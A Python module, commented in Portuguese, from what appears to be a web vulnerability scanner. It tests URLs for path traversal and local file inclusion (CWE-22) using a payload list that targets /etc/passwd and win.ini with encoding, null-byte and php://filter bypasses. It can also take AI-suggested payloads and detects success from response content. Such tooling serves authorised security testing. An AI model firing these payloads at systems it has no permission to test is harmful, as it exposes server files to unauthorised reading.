# vuln/path_traversal.py — Path Traversal / LFI
import base64
import re
import time
from urllib.parse import urlparse

from vuln.base import TestadorBase, Resultado, payload_seguro, montar_sessao

payloads_base = [
    {"valor": "../../../../etc/passwd", "tecnica": "unix 4 levels"},
    {"valor": "../../../../../etc/passwd", "tecnica": "unix 5 levels"},
    {"valor": "....//....//....//etc/passwd", "tecnica": "bypass ....//"},
    {"valor": "..%2f..%2f..%2fetc%2fpasswd", "tecnica": "url-encoded"},
    {"valor": "..%252f..%252f..%252fetc%252fpasswd", "tecnica": "double url-encoded"},
    {"valor": "..\\..\\..\\..\\windows\\win.ini", "tecnica": "windows win.ini"},
    {"valor": "/etc/passwd", "tecnica": "absolute path"},
    {"valor": "/etc/passwd%00", "tecnica": "null byte (php antigo)"},
    {"valor": "php://filter/convert.base64-encode/resource=/etc/passwd", "tecnica": "php filter"},
]


class TestadorPathTraversal(TestadorBase):
    tipo = "Path Traversal"
    cwe = "CWE-22"
    severidade = "HIGH"
    payloads_base = payloads_base

    def testar(self, url, baseline, usar_ia=True):
        resultados = []
        payloads = list(self.payloads_base)
        if usar_ia:
            ia = self._pedir_payloads_ia(url, "traversal")
            vistos = {p["valor"] for p in payloads}
            for p in ia:
                v = p.get("valor", "")
                if v and v not in vistos:
                    payloads.append({"valor": v, "tecnica": p.get("tecnica", "ia")})
                    vistos.add(v)

        total = len(payloads)
        for i, p in enumerate(payloads, 1):
            valor = p["valor"]
            tecnica = p.get("tecnica", "")
            if not payload_seguro(valor):
                self._imprimir(i, total, tecnica, False)
                continue

            # Monta URL: tenta query string, depois path
            test_url = self._injetar(url, valor)
            try:
                resp, dt = self._fazer_requisicao(test_url)
            except Exception:
                self._imprimir(i, total, tecnica, False)
                continue

            corpo = resp.text or ""
            funcionou = False
            evidencia = ""
            score = 0

            # /etc/passwd
            if "root:x:" in corpo and (baseline is None or "root:x:" not in baseline.body_sample):
                funcionou = True
                evidencia = "/etc/passwd exposto"
                score = 95
            # win.ini
            elif "[extensions]" in corpo and "for 16-bit app support" in corpo:
                if baseline is None or "[extensions]" not in baseline.body_sample:
                    funcionou = True
                    evidencia = "win.ini exposto"
                    score = 95
            # php://filter base64
            elif "php://filter" in valor:
                try:
                    # tenta decodificar base64 em trechos do corpo
                    for b64_match in re.findall(r"[A-Za-z0-9+/=]{20,}", corpo):
                        dec = base64.b64decode(b64_match).decode("utf-8", errors="ignore")
                        if "root:x:" in dec:
                            funcionou = True
                            evidencia = "php://filter decodificado contém /etc/passwd"
                            score = 95
                            break
                except Exception:
                    pass

            self._imprimir(i, total, tecnica, funcionou, score if funcionou else None)

            if funcionou:
                resultados.append(Resultado(
                    tipo=self.tipo, payload=valor, tecnica=tecnica,
                    funcionou=True, score=score, evidencia=evidencia,
                    url_testada=test_url, status_http=resp.status_code,
                    tempo_ms=int(dt * 1000), cwe=self.cwe, severidade=self.severidade,
                ))
            time.sleep(0.25)
        return resultados


if __name__ == "__main__":
    import sys
    from vuln.base import Baseline, montar_sessao
    url = sys.argv[1] if len(sys.argv) > 1 else input("URL: ")
    s = montar_sessao()
    b = Baseline.capturar(s, url)
    for r in TestadorPathTraversal(s).testar(url, b, usar_ia=False):
        print(r)